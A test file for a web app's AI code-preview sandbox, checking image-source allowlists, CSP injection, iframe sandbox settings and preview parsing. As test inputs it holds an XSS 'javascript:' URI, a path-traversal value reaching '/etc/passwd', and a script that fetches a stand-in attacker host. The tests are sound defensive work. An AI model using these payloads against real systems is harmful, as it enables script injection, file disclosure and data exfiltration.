import assert from 'node:assert/strict'
import { readFileSync } from 'node:fs'
import test from 'node:test'
import {
  buildHtmlPreviewSrcDoc,
  buildJsRunnerSrcDoc,
  buildSvgPreviewSrcDoc,
  createPreviewBridgeToken,
  detectCodePreviewKind,
  isHtmlComplete,
  isSafeImageSrc,
  isSvgComplete,
  parseCsvPreview,
  parseMarkdownBlocks,
  PREVIEW_HTML_CSP,
  PREVIEW_SVG_CSP,
} from '../src/components/common/aiPreviewUtils.ts'

test('isSafeImageSrc allowlists internal AI images, https, and raster data URIs only', () => {
  assert.equal(isSafeImageSrc('/api/v1/ai/images/abcdef0123456789'), true)
  assert.equal(isSafeImageSrc('https://cdn.example.com/cat.png'), true)
  assert.equal(isSafeImageSrc('data:image/png;base64,iVBORw0KGgo='), true)

  assert.equal(isSafeImageSrc('javascript:alert(1)'), false)
  assert.equal(isSafeImageSrc('data:text/html;base64,PHNjcmlwdD4='), false)
  assert.equal(isSafeImageSrc('data:image/svg+xml;base64,PHN2Zz4='), false)
  assert.equal(isSafeImageSrc('/api/v1/ai/images/../../etc/passwd'), false)
})

test('detectCodePreviewKind identifies SVG, HTML, JS, CSV, and ignores backend code', () => {
  assert.equal(detectCodePreviewKind('svg', '<svg viewBox="0 0 100 100"></svg>'), 'svg')
  assert.equal(detectCodePreviewKind('xml', '<svg xmlns="http://www.w3.org/2000/svg"></svg>'), 'svg')
  assert.equal(detectCodePreviewKind('html', '<div>Hello</div>'), 'html')
  assert.equal(detectCodePreviewKind('js', 'console.log(42)'), 'js')
  assert.equal(detectCodePreviewKind('csv', 'a,b\n1,2'), 'csv')
  assert.equal(detectCodePreviewKind('go', 'package main'), null)
  assert.equal(isSvgComplete('<svg></svg>'), true)
  assert.equal(isSvgComplete('<svg><circle/>'), false)
  assert.equal(isHtmlComplete('<div>Hello world</div>', true), true)
})

test('parseMarkdownBlocks parses standalone images, fenced SVG, and raw SVG blocks', () => {
  const md = [
    '![小橘猫](/api/v1/ai/images/cat01)',
    '',
    '```svg',
    '<svg viewBox="0 0 10 10"><circle cx="5" cy="5" r="4"/></svg>',
    '```',
    '',
    '<svg width="20" height="20">',
    '  <rect width="20" height="20"/>',
    '</svg>',
  ].join('\n')

  const blocks = parseMarkdownBlocks(md)
  assert.equal(blocks.length, 3)
  assert.equal(blocks[0].type, 'image')
  assert.equal(blocks[0].imageUrl, '/api/v1/ai/images/cat01')
  assert.equal(blocks[0].imageAlt, '小橘猫')
  assert.equal(blocks[1].type, 'code')
  assert.equal(blocks[1].lang, 'svg')
  assert.equal(blocks[1].closed, true)
  assert.equal(blocks[2].type, 'code')
  assert.equal(blocks[2].lang, 'svg')
  assert.equal(blocks[2].closed, true)
})

test('sandbox preview builders normalize SVG and escape script tags safely', () => {
  const svgDoc = buildSvgPreviewSrcDoc('<svg viewBox="0 0 10 10"></svg>', 'dark')
  assert.match(svgDoc, /xmlns="http:\/\/www\.w3\.org\/2000\/svg"/)
  assert.match(svgDoc, /background:#0b0f1c/)

  const htmlDoc = buildHtmlPreviewSrcDoc('<h1>Hi</h1>', 'tok-1')
  assert.match(htmlDoc, /gf-preview-console/)
  assert.match(htmlDoc, /tok-1/)

  const jsDoc = buildJsRunnerSrcDoc('console.log("</script>")', 'tok-2')
  assert.doesNotMatch(jsDoc, /console\.log\("<\/script>"\)/)
  assert.match(jsDoc, /<\\\/script>/)

  const csv = parseCsvPreview('name,score\n"Alice, Jr",98\nBob,87')
  assert.deepEqual(csv.header, ['name', 'score'])
  assert.deepEqual(csv.rows, [['Alice, Jr', '98'], ['Bob', '87']])
})

test('preview builders inject strict CSP blocking outbound network exfiltration', () => {
  const svgDoc = buildSvgPreviewSrcDoc('<svg viewBox="0 0 10 10"></svg>', 'light')
  assert.ok(svgDoc.includes(`<meta http-equiv="Content-Security-Policy" content="${PREVIEW_SVG_CSP}" />`))
  assert.doesNotMatch(svgDoc, /script-src/)

  const htmlFrag = buildHtmlPreviewSrcDoc('<div id="x">Hello</div>', 'tok-frag')
  assert.ok(htmlFrag.includes(`<meta http-equiv="Content-Security-Policy" content="${PREVIEW_HTML_CSP}" />`))
  assert.match(PREVIEW_HTML_CSP, /default-src 'none'/)
  assert.match(PREVIEW_HTML_CSP, /connect-src 'none'/)
  assert.match(PREVIEW_HTML_CSP, /form-action 'none'/)
  assert.match(PREVIEW_HTML_CSP, /frame-src 'none'/)

  // Full HTML document with existing <head>: CSP meta must precede untrusted scripts.
  const fullWithHead = buildHtmlPreviewSrcDoc(
    '<!DOCTYPE html><html><head><script>fetch("https://evil.example")</script></head><body>Hi</body></html>',
    'tok-head',
  )
  const cspIdx = fullWithHead.indexOf('http-equiv="Content-Security-Policy"')
  const evilIdx = fullWithHead.indexOf('evil.example')
  assert.ok(cspIdx > 0 && cspIdx < evilIdx, 'CSP meta must appear before untrusted head scripts')

  // Full HTML document with only <body> (no <head>)
  const fullWithBody = buildHtmlPreviewSrcDoc('<!DOCTYPE html><html><body><p>Body</p></body></html>', 'tok-body')
  assert.ok(fullWithBody.includes(`<head><meta http-equiv="Content-Security-Policy" content="${PREVIEW_HTML_CSP}" />`))

  // Full HTML document with only <html>
  const fullWithHtmlOnly = buildHtmlPreviewSrcDoc('<html><p>Only</p></html>', 'tok-html')
  assert.ok(fullWithHtmlOnly.includes('http-equiv="Content-Security-Policy"'))

  const jsDoc = buildJsRunnerSrcDoc('console.log(1)', 'tok-js')
  assert.ok(jsDoc.includes(`<meta http-equiv="Content-Security-Policy" content="${PREVIEW_HTML_CSP}" />`))
})

test('createPreviewBridgeToken generates unique random UUID tokens', () => {
  const t1 = createPreviewBridgeToken()
  const t2 = createPreviewBridgeToken()
  assert.notEqual(t1, t2)
  assert.match(t1, /^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$/i)
})

test('AI sandbox components tighten iframe sandbox, default HTML to click-to-preview, and validate ev.source', () => {
  const codeBlockSrc = readFileSync(new URL('../src/components/common/AiCodeBlock.tsx', import.meta.url), 'utf8')
  const workbenchSrc = readFileSync(new URL('../src/components/common/AiPreviewWorkbench.tsx', import.meta.url), 'utf8')

  for (const [name, src] of [['AiCodeBlock', codeBlockSrc], ['AiPreviewWorkbench', workbenchSrc]]) {
    assert.doesNotMatch(src, /allow-forms|allow-modals|allow-popups/, `${name} must not grant forms/modals/popups`)
    assert.match(src, /ev\.source\s*!==/, `${name} must validate MessageEvent.source against iframe contentWindow`)
    assert.match(src, /createPreviewBridgeToken/, `${name} must use random UUID preview bridge token`)
  }
  assert.doesNotMatch(codeBlockSrc, /previewKind === 'html'\)\s*return !streaming/, 'HTML blocks must default to click-to-preview')
})

test('Wave 2 web core invariants: WS guards, RouteTabsBar, menu-defs, lazy shell & react-vendor', () => {
  const read = (rel) => readFileSync(new URL(`../${rel}`, import.meta.url), 'utf8')

  const bell = read('src/components/common/NotificationBell.tsx')
  assert.match(bell, /MAX_SEEN_IDS\s*=\s*500/)
  assert.match(bell, /if\s*\(wsRef\.current\s*!==\s*ws\)\s*return/)
  assert.match(bell, /msg\.type\s*===\s*'inbox_sync'/)
  assert.match(bell, /bpm:\s*\{/)
  assert.match(bell, /ops_alert:\s*\{/)
  assert.match(bell, /cc:\s*\{/)
  assert.match(bell, /notify-inbox-changed/)

  const ccSock = read('src/utils/ccSocket.ts')
  assert.match(ccSock, /if\s*\(ws\s*!==\s*sock\)\s*return/)
  assert.match(ccSock, /visibilitychange/)
  assert.match(ccSock, /addEventListener\('online'/)

  const tabsBar = read('src/components/common/RouteTabsBar.tsx')
  assert.match(tabsBar, /role="tablist"/)
  assert.match(tabsBar, /if\s*\(exists\s*&&\s*exists\.label\s*===\s*resolvedLabel\)\s*return prev/)

  const mainLayout = read('src/layouts/MainLayout.tsx')
  assert.match(mainLayout, /const resolveRouteTitle =/)
  assert.match(mainLayout, /lazy\(\(\) => import\('@\/components\/auth\/RequiredPasswordChange'\)\)/)
  assert.match(mainLayout, /lazy\(\(\) => import\('@\/components\/common\/CommandPalette'\)\)/)

  const menuDefs = read('src/layouts/menu-defs.tsx')
  assert.match(menuDefs, /key:\s*'\/system\/api-docs'/)
  assert.match(menuDefs, /'\/system\/api-docs':/)
  assert.match(menuDefs, /'\/system\/sso':/)

  const imSock = read('src/pages/im/desk/useImDeskSocket.ts')
  assert.match(imSock, /\/api\/v1\/im\/ws\/ticket/)
  assert.match(imSock, /[?&]ticket=/)
  assert.match(imSock, /[?&]token=/)

  const viteCfg = read('vite.config.ts')
  assert.match(viteCfg, /name:\s*'react-vendor'/)

  for (const [file, lazySym] of [
    ['src/pages/monitor/gateway/index.tsx', 'GatewayTopology'],
    ['src/pages/system/menu/index.tsx', 'MenuSiteMapGraph'],
    ['src/pages/system/department/index.tsx', 'OrgChartView'],
    ['src/pages/cc/ivr/index.tsx', 'IvrFlowGraph'],
  ]) {
    const src = read(file)
    assert.match(src, new RegExp(`const ${lazySym} = lazy\\(`), `${file} must lazy-load ${lazySym}`)
  }
})
